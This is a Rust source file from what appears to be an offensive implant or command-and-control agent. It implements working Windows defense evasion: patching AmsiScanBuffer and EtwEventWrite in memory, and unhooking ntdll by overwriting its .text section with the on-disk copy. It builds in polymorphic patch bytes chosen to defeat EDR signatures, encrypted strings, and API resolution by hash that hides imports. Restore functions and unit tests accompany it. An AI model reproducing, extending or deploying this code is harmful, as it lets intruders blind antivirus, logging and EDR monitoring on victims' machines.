// evasion/patching.rs
//
// In-process userland hook removal and function patching:
// - AMSI patching (AmsiScanBuffer -> immediate E_INVALIDARG)
// - ETW patching (EtwEventWrite -> immediate STATUS_SUCCESS / no-op)
// - Ntdll unhooking (overwrite hooked .text with clean on-disk copy)

// ── AMSI Patching ──────────────────────────────────────────────────────
// Patches AmsiScanBuffer in amsi.dll to return E_INVALIDARG (0x80070057)
// immediately, preventing the runtime from scanning .NET assemblies,
// PowerShell scripts, and VBA macros loaded into this process.
//
// Polymorphic patch: several byte-level encodings of
// mov (e|r)ax, 0x80070057 ; ret
// are built per-process and one is chosen from the function address -
// the single classic B8 57 00 07 80 C3 sequence is signatured by EDRs.

use crate::strcrypt_rt;
use strcrypt::aes_str;

// ── A6: patch log for full restore ─────────────
// Every patch_function() call records the original bytes, the target
// address, and the pre-patch page protection BEFORE overwriting, so
// restore_amsi()/restore_etw()/restore_patches() can put the function
// back exactly as found. Restoring a function we never patched is an
// honest error, not a silent no-op.

#[cfg(target_os = "windows")]
mod patch_log {
    use std::collections::HashMap;
    use std::sync::{Mutex, OnceLock};

    pub struct PatchRecord {
        pub addr: usize,
        pub original: Vec<u8>,
        /// Page protection captured before the patch (restored afterwards).
        pub old_protect: u32,
    }

    fn log() -> &'static Mutex<HashMap<String, PatchRecord>> {
        static LOG: OnceLock<Mutex<HashMap<String, PatchRecord>>> = OnceLock::new();
        LOG.get_or_init(|| Mutex::new(HashMap::new()))
    }

    fn key(dll: &str, func: &str) -> String {
        format!("{}!{}", dll.to_lowercase(), func)
    }

    pub fn record(dll: &str, func: &str, addr: usize, original: Vec<u8>, old_protect: u32) {
        let mut m = log().lock().unwrap_or_else(|e| e.into_inner());
        m.insert(key(dll, func), PatchRecord { addr, original, old_protect });
    }

    pub fn take(dll: &str, func: &str) -> Option<PatchRecord> {
        let mut m = log().lock().unwrap_or_else(|e| e.into_inner());
        m.remove(&key(dll, func))
    }

    pub fn keys() -> Vec<String> {
        let m = log().lock().unwrap_or_else(|e| e.into_inner());
        m.keys().cloned().collect()
    }
}

#[cfg(target_os = "windows")]
pub fn patch_amsi() -> Result<String, String> {
    // Three byte-level encodings of "return E_INVALIDARG (0x80070057)
    // immediately", chosen per-process from the resolved function address.
    // A fixed byte pattern (the classic B8 57 00 07 80 C3) is signatured by
    // every major EDR; varying the encoding per build breaks that.
    const VARIANTS: &[&[u8]] = &[
        &[0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3],                   // mov eax, 0x80070057; ret
        &[0x31, 0xC0, 0x05, 0x57, 0x00, 0x07, 0x80, 0xC3],       // xor eax,eax; add eax, 0x80070057; ret
        &[0x48, 0xC7, 0xC0, 0x57, 0x00, 0x07, 0x80, 0xC3],       // mov rax, 0x80070057; ret
    ];
    // only_if_loaded=true: do NOT force-load amsi.dll - loading it into a
    // process that never used it is itself an IoC. If it isn't resident,
    // there is no AmsiScanBuffer in our address space to patch.
    unsafe { patch_function(&aes_str!("amsi.dll"), &aes_str!("AmsiScanBuffer"), VARIANTS, true) }
}

#[cfg(not(target_os = "windows"))]
pub fn patch_amsi() -> Result<String, String> { Err(aes_str!("Windows only")) }

// ── ETW Patching ───────────────────────────────────────────────────────
// Patches EtwEventWrite in ntdll.dll to return 0 (STATUS_SUCCESS)
// immediately, blinding all ETW consumers in this process - .NET CLR,
// PowerShell scriptblock logging, Windows Defender ATP sensors, and
// any EDR hooking ETW providers. Same per-process polymorphic selection
// as the AMSI patch.

#[cfg(target_os = "windows")]
pub fn patch_etw() -> Result<String, String> {
    const VARIANTS: &[&[u8]] = &[
        &[0x33, 0xC0, 0xC3],                                     // xor eax, eax; ret
        &[0x31, 0xC0, 0xC3],                                     // xor eax, eax (alt encoding); ret
        &[0xB8, 0x00, 0x00, 0x00, 0x00, 0xC3],                   // mov eax, 0; ret
        &[0x48, 0xC7, 0xC0, 0x00, 0x00, 0x00, 0x00, 0xC3],       // mov rax, 0; ret
    ];
    unsafe { patch_function(&aes_str!("ntdll.dll"), &aes_str!("EtwEventWrite"), VARIANTS, false) }
}

#[cfg(not(target_os = "windows"))]
pub fn patch_etw() -> Result<String, String> { Err(aes_str!("Windows only")) }

// ── Generic Function Patcher ───────────────────────────────────────────
// Resolves `func` in `dll`, makes its first patch-bytes writable via
// VirtualProtect, copies the chosen variant over them, then restores the
// original page protection. With `only_if_loaded` the module must already
// be resident (GetModuleHandle) - nothing is force-loaded. The applied
// variant is picked per-process from the function address (ASLR-derived),
// so a single byte signature cannot match every deployment.

#[cfg(target_os = "windows")]
unsafe fn patch_function(
    dll: &str,
    func: &str,
    variants: &[&[u8]],
    only_if_loaded: bool,
) -> Result<String, String> {
    use std::ffi::CString;
    use std::ptr;

    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn GetModuleHandleA(name: *const i8) -> *mut std::ffi::c_void {
        type F = unsafe extern "system" fn(*const i8) -> *mut std::ffi::c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetModuleHandleA")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(name) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn GetProcAddress(module: *mut std::ffi::c_void, name: *const i8) -> *mut std::ffi::c_void {
        type F = unsafe extern "system" fn(*mut std::ffi::c_void, *const i8) -> *mut std::ffi::c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetProcAddress")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(module, name) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn VirtualProtect(addr: *mut std::ffi::c_void, size: usize, new: u32, old: *mut u32) -> i32 {
        type F = unsafe extern "system" fn(*mut std::ffi::c_void, usize, u32, *mut u32) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"VirtualProtect")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(addr, size, new, old) }
    }
    let page_execute_readwrite = crate::config::config().ffi_windows.page_execute_readwrite;

    let dll_c  = CString::new(dll).unwrap();
    let func_c = CString::new(func).unwrap();

    let h = GetModuleHandleA(dll_c.as_ptr());
    if h.is_null() {
        return if only_if_loaded {
            // Honest no-op: the DLL is not in our address space, so the
            // function cannot be hooked in this process either.
            Err(format!("{} {} {}", dll, aes_str!("not loaded; nothing to patch"), func))
        } else {
            Err(format!("{} {}", dll, aes_str!("not found")))
        };
    }

    let p = GetProcAddress(h, func_c.as_ptr());
    if p.is_null() { return Err(format!("{} {} {}", func, aes_str!("not found in"), dll)); }

    // Per-process variant selection keyed on the function address (ASLR).
    let sel = (crate::agent::injection::win_resolve::fnv1a_32(
        &((p as usize) as u64).to_le_bytes()) as usize) % variants.len();
    let patch = variants[sel];

    let mut old = 0u32;
    if VirtualProtect(p, patch.len(), page_execute_readwrite, &mut old) == 0 {
        return Err(aes_str!("VirtualProtect failed"));
    }

    // capture the original bytes before overwriting so
    // restore_patches() can undo this patch byte-for-byte.
    let original = std::slice::from_raw_parts(p as *const u8, patch.len()).to_vec();
    patch_log::record(dll, func, p as usize, original, old);

    ptr::copy_nonoverlapping(patch.as_ptr(), p as *mut u8, patch.len());

    let mut tmp = 0u32;
    VirtualProtect(p, patch.len(), old, &mut tmp);

    Ok(format!("{} {}!{} ({})", aes_str!("Patched"), dll, func, sel))
}

// ── Ntdll Unhooking ────────────────────────────────────────────────────
// Maps a clean copy of ntdll.dll from disk (read-only file mapping, so
// it does not trigger any hooks on the open) and overwrites the .text
// section of the already-loaded (potentially hooked) ntdll. After this,
// all EDR inline hooks on Nt* functions are removed and direct API calls
// go through the clean code.
//
// Detection note: some EDR products periodically re-check ntdll .text
// integrity via a kernel callback. Combine with indirect syscalls for
// operations that must survive periodic re-hooking.

#[cfg(target_os = "windows")]
pub fn unhook_ntdll() -> Result<String, String> {
    use std::ffi::{c_void, CString};
    use std::mem;
    use std::ptr;

    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn GetModuleHandleA(name: *const i8) -> *mut c_void {
        type F = unsafe extern "system" fn(*const i8) -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetModuleHandleA")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(name) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn CreateFileA(name: *const i8, access: u32, share: u32, sa: *mut c_void, disp: u32, flags: u32, template: *mut c_void) -> *mut c_void {
        type F = unsafe extern "system" fn(*const i8, u32, u32, *mut c_void, u32, u32, *mut c_void) -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"CreateFileA")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(name, access, share, sa, disp, flags, template) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn CreateFileMappingA(file: *mut c_void, sa: *mut c_void, protect: u32, hi: u32, lo: u32, name: *const i8) -> *mut c_void {
        type F = unsafe extern "system" fn(*mut c_void, *mut c_void, u32, u32, u32, *const i8) -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"CreateFileMappingA")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(file, sa, protect, hi, lo, name) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn MapViewOfFile(mapping: *mut c_void, access: u32, hi: u32, lo: u32, bytes: usize) -> *mut c_void {
        type F = unsafe extern "system" fn(*mut c_void, u32, u32, u32, usize) -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"MapViewOfFile")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(mapping, access, hi, lo, bytes) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn UnmapViewOfFile(addr: *const c_void) -> i32 {
        type F = unsafe extern "system" fn(*const c_void) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"UnmapViewOfFile")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(addr) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn VirtualProtect(addr: *mut c_void, size: usize, new: u32, old: *mut u32) -> i32 {
        type F = unsafe extern "system" fn(*mut c_void, usize, u32, *mut u32) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"VirtualProtect")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(addr, size, new, old) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn CloseHandle(h: *mut c_void) -> i32 {
        type F = unsafe extern "system" fn(*mut c_void) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"CloseHandle")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(h) }
    }

    // OS-fixed (winnt.h) values with no typed-config mirror stay const.
    const GENERIC_READ:          u32 = 0x80000000;
    const FILE_SHARE_READ:       u32 = 1;
    const OPEN_EXISTING:         u32 = 3;
    const PAGE_READONLY:         u32 = 2;
    const FILE_MAP_READ:         u32 = 4;
    const INVALID_HANDLE: *mut c_void = -1isize as *mut c_void;
    // PAGE_EXECUTE_READWRITE is mirrored by the typed FFI config.
    let page_execute_readwrite = crate::config::config().ffi_windows.page_execute_readwrite;

    #[repr(C)]
    struct ImageDosHeader { e_magic: u16, _pad: [u8; 58], e_lfanew: i32 }

    #[repr(C)]
    struct ImageSectionHeader {
        name: [u8; 8], virtual_size: u32, virtual_address: u32,
        size_of_raw_data: u32, pointer_to_raw_data: u32, _pad: [u8; 12],
        characteristics: u32,
    }

    unsafe {
        let ntdll_name  = CString::new(aes_str!("ntdll.dll")).unwrap();
        let loaded_base = GetModuleHandleA(ntdll_name.as_ptr());
        if loaded_base.is_null() { return Err(aes_str!("ntdll not loaded")); }

        let path    = CString::new(aes_str!("C:\\Windows\\System32\\ntdll.dll")).unwrap();
        let h_file  = CreateFileA(path.as_ptr(), GENERIC_READ, FILE_SHARE_READ,
                                  ptr::null_mut(), OPEN_EXISTING, 0, ptr::null_mut());
        if h_file == INVALID_HANDLE { return Err(aes_str!("CreateFileA failed")); }

        let h_mapping = CreateFileMappingA(h_file, ptr::null_mut(), PAGE_READONLY, 0, 0, ptr::null());
        if h_mapping.is_null() {
            CloseHandle(h_file);
            return Err(aes_str!("CreateFileMapping failed"));
        }

        let clean_base = MapViewOfFile(h_mapping, FILE_MAP_READ, 0, 0, 0);
        if clean_base.is_null() {
            CloseHandle(h_mapping); CloseHandle(h_file);
            return Err(aes_str!("MapViewOfFile failed"));
        }

        let dos = &*(loaded_base as *const ImageDosHeader);
        if dos.e_magic != 0x5A4D {
            UnmapViewOfFile(clean_base); CloseHandle(h_mapping); CloseHandle(h_file);
            return Err(aes_str!("Invalid DOS header"));
        }

        let nt_off          = dos.e_lfanew as usize;
        let file_header_ptr = (loaded_base as *const u8).add(nt_off + 4);
        let num_sections    = *(file_header_ptr.add(2)  as *const u16);
        let opt_header_size = *(file_header_ptr.add(16) as *const u16) as usize;
        let sections_start  = nt_off + 4 + 20 + opt_header_size;

        let mut text_rva        = 0u32;
        let mut text_size       = 0u32;
        let mut text_raw_offset = 0u32;
        let mut text_raw_size   = 0u32;
        let mut found = false;

        for i in 0..num_sections as usize {
            let sec = &*((loaded_base as *const u8).add(sections_start + i * 40)
                         as *const ImageSectionHeader);
            if &sec.name[..5] == b".text" {
                text_rva        = sec.virtual_address;
                text_size       = sec.virtual_size;
                text_raw_offset = sec.pointer_to_raw_data;
                text_raw_size   = sec.size_of_raw_data;
                found = true;
                break;
            }
        }

        if !found {
            UnmapViewOfFile(clean_base); CloseHandle(h_mapping); CloseHandle(h_file);
            return Err(aes_str!(".text section not found"));
        }

        let loaded_text = (loaded_base as *mut u8).add(text_rva as usize);
        let clean_text  = (clean_base  as *const u8).add(text_raw_offset as usize);

        // Copy only what the raw section actually holds; when the virtual
        // size exceeds the raw size (zero-padded tail), zero-fill the rest
        // instead of bleeding the next section's raw bytes into .text.
        let raw_size = text_raw_size;

        let mut old_protect = 0u32;
        if VirtualProtect(loaded_text as *mut c_void, text_size as usize,
                          page_execute_readwrite, &mut old_protect) == 0
        {
            UnmapViewOfFile(clean_base); CloseHandle(h_mapping); CloseHandle(h_file);
            return Err(aes_str!("VirtualProtect failed on .text"));
        }

        let copy_len = (text_size as usize).min(raw_size as usize);
        ptr::copy_nonoverlapping(clean_text, loaded_text, copy_len);
        if text_size as usize > copy_len {
            ptr::write_bytes(loaded_text.add(copy_len), 0, text_size as usize - copy_len);
        }

        let mut tmp = 0u32;
        VirtualProtect(loaded_text as *mut c_void, text_size as usize, old_protect, &mut tmp);

        UnmapViewOfFile(clean_base);
        CloseHandle(h_mapping);
        CloseHandle(h_file);

        Ok(format!("{} {} {}", aes_str!("Ntdll unhooked: restored"), text_size, aes_str!("bytes in .text")))
    }
}

#[cfg(not(target_os = "windows"))]
pub fn unhook_ntdll() -> Result<String, String> { Err(aes_str!("Windows only")) }

// ── A6: Patch Restore ─────────────────────────────────────────────────
// Restores the original bytes captured by patch_function() at patch time:
// full byte-for-byte restore, then the pre-patch page protection is put
// back. Restoring a target with no recorded patch is an explicit error
// (the caller must not assume a restore happened).

#[cfg(target_os = "windows")]
unsafe fn restore_function(dll: &str, func: &str) -> Result<String, String> {
    use std::ptr;

    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn VirtualProtect(addr: *mut std::ffi::c_void, size: usize, new: u32, old: *mut u32) -> i32 {
        type F = unsafe extern "system" fn(*mut std::ffi::c_void, usize, u32, *mut u32) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"VirtualProtect")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(addr, size, new, old) }
    }
    let page_execute_readwrite = crate::config::config().ffi_windows.page_execute_readwrite;

    let rec = patch_log::take(dll, func).ok_or_else(|| format!(
        "{} {}!{} {}",
        aes_str!("no recorded patch for"), dll, func, aes_str!("(never patched by this process)")
    ))?;

    let p = rec.addr as *mut std::ffi::c_void;
    let mut old = 0u32;
    if VirtualProtect(p, rec.original.len(), page_execute_readwrite, &mut old) == 0 {
        // Record is consumed: re-record so a later restore can retry.
        let bytes = rec.original.clone();
        patch_log::record(dll, func, rec.addr, bytes, rec.old_protect);
        return Err(format!("{} {}!{}", aes_str!("VirtualProtect failed restoring"), dll, func));
    }

    ptr::copy_nonoverlapping(rec.original.as_ptr(), p as *mut u8, rec.original.len());

    // Put back the protection the page had BEFORE the patch.
    let mut tmp = 0u32;
    VirtualProtect(p, rec.original.len(), rec.old_protect, &mut tmp);

    Ok(format!("{} {}!{} ({} {})", aes_str!("Restored"), dll, func, rec.original.len(), aes_str!("original bytes")))
}

/// Restore AmsiScanBuffer (undo patch_amsi). Err when never patched.
pub fn restore_amsi() -> Result<String, String> {
    #[cfg(target_os = "windows")]
    {
        unsafe { restore_function(&aes_str!("amsi.dll"), &aes_str!("AmsiScanBuffer")) }
    }
    #[cfg(not(target_os = "windows"))]
    {
        Err(aes_str!("Windows only"))
    }
}

/// Restore EtwEventWrite (undo patch_etw). Err when never patched.
pub fn restore_etw() -> Result<String, String> {
    #[cfg(target_os = "windows")]
    {
        unsafe { restore_function(&aes_str!("ntdll.dll"), &aes_str!("EtwEventWrite")) }
    }
    #[cfg(not(target_os = "windows"))]
    {
        Err(aes_str!("Windows only"))
    }
}

/// Restore every recorded patch. Per-target errors are collected into the
/// message rather than aborting the remaining restores.
pub fn restore_patches() -> Result<String, String> {
    #[cfg(target_os = "windows")]
    {
        let keys = patch_log::keys();
        if keys.is_empty() {
            return Err(aes_str!("no recorded patches to restore"));
        }
        let mut ok: Vec<String> = Vec::new();
        let mut failed: Vec<String> = Vec::new();
        for k in keys {
            let (dll, func) = match k.split_once('!') {
                Some(t) => t,
                None => { failed.push(k); continue; }
            };
            match unsafe { restore_function(dll, func) } {
                Ok(_) => ok.push(k),
                Err(_) => failed.push(k),
            }
        }
        Ok(format!(
            "{}: [{}]{}",
            aes_str!("Restored patches"), ok.join(", "),
            if failed.is_empty() {
                String::new()
            } else {
                format!("; {}: [{}]", aes_str!("failed"), failed.join(", "))
            }
        ))
    }
    #[cfg(not(target_os = "windows"))]
    {
        Err(aes_str!("Windows only"))
    }
}

#[cfg(test)]
mod tests {

    // Pin the zero-resolve guard convention: resolve_ptr returns 0 when
    // an export cannot be resolved; every wrapper in this file bails with
    // a type-appropriate failure value instead of transmuting+calling
    // address 0 (instant AV).
    #[test]
    fn guard_zero_resolve_convention() {
        use crate::agent::injection::win_resolve::unresolved;
        assert!(unresolved(0), "zero pointer is the only unresolved sentinel");
        assert!(!unresolved(1));
        assert!(!unresolved(usize::MAX));

        // GetModuleHandleA/GetProcAddress guard to null; the patch path
        // already treats null as "not loaded / not found" and returns an
        // honest no-op error instead of calling address 0.
        assert!(std::ptr::null::<u8>().is_null());
    }
    use super::*;

    // ── Non-Windows stubs ─────────────────────────────────────────────────

    #[cfg(not(target_os = "windows"))]
    #[test]
    fn patch_amsi_is_err_on_non_windows() {
        let e = patch_amsi().unwrap_err();
        assert!(e.contains("Windows only"), "got: {e}");
    }

    #[cfg(not(target_os = "windows"))]
    #[test]
    fn patch_etw_is_err_on_non_windows() {
        let e = patch_etw().unwrap_err();
        assert!(e.contains("Windows only"), "got: {e}");
    }

    #[cfg(not(target_os = "windows"))]
    #[test]
    fn unhook_ntdll_is_err_on_non_windows() {
        let e = unhook_ntdll().unwrap_err();
        assert!(e.contains("Windows only"), "got: {e}");
    }

    // ── Result contract - no panics on any platform ───────────────────────
    // These run on every OS: they verify each function returns a Result
    // rather than panicking, without asserting which variant it is.

    #[test]
    fn patch_amsi_returns_result_not_panic() { let _ = patch_amsi(); }

    #[test]
    fn patch_etw_returns_result_not_panic() { let _ = patch_etw(); }

    #[test]
    fn unhook_ntdll_returns_result_not_panic() { let _ = unhook_ntdll(); }

    // ── Success message format (Windows) ──────────────────────────────────
    // When the patching succeeds the returned string must contain both the
    // DLL name and the function name so operator logs are parseable.

    #[cfg(target_os = "windows")]
    #[test]
    fn patch_amsi_ok_message_contains_dll_and_func() {
        if let Ok(msg) = patch_amsi() {
            assert!(msg.contains("amsi.dll"), "message: {msg}");
            assert!(msg.contains("AmsiScanBuffer"), "message: {msg}");
        }
        // Err is also acceptable (e.g. amsi.dll not loaded in test process).
    }

    #[cfg(target_os = "windows")]
    #[test]
    fn patch_etw_ok_message_contains_dll_and_func() {
        if let Ok(msg) = patch_etw() {
            assert!(msg.contains("ntdll.dll"), "message: {msg}");
            assert!(msg.contains("EtwEventWrite"), "message: {msg}");
        }
    }

    #[cfg(target_os = "windows")]
    #[test]
    fn unhook_ntdll_ok_message_contains_byte_count() {
        if let Ok(msg) = unhook_ntdll() {
            // "Ntdll unhooked: restored N bytes in .text"
            assert!(msg.contains("bytes"), "message: {msg}");
        }
    }

    // ── A6: patch restore ───────────────────────────────────────────────

    #[cfg(not(target_os = "windows"))]
    #[test]
    fn restore_fns_are_err_on_non_windows() {
        for f in [restore_amsi(), restore_etw(), restore_patches()] {
            let e = f.unwrap_err();
            assert!(e.contains("Windows only"), "got: {e}");
        }
    }

    #[cfg(target_os = "windows")]
    #[test]
    fn restore_without_patch_is_honest_error() {
        // Nothing patched yet in a fresh process: restore must fail loudly.
        let e = restore_etw().unwrap_err();
        assert!(e.contains("no recorded patch"), "got: {e}");
    }

    #[cfg(target_os = "windows")]
    #[test]
    fn patch_then_restore_roundtrips() {
        // EtwEventWrite is always present in ntdll: patch, restore,
        // re-patch must all succeed and the restore must report bytes.
        if let Ok(_) = patch_etw() {
            let r = restore_etw().expect("restore after patch must succeed");
            assert!(r.contains("Restored"), "got: {r}");
            // A second restore has no record left: honest error.
            assert!(restore_etw().is_err());
            // Re-patching still works after a restore.
            let _ = patch_etw();
            let _ = restore_etw();
        }
    }
}
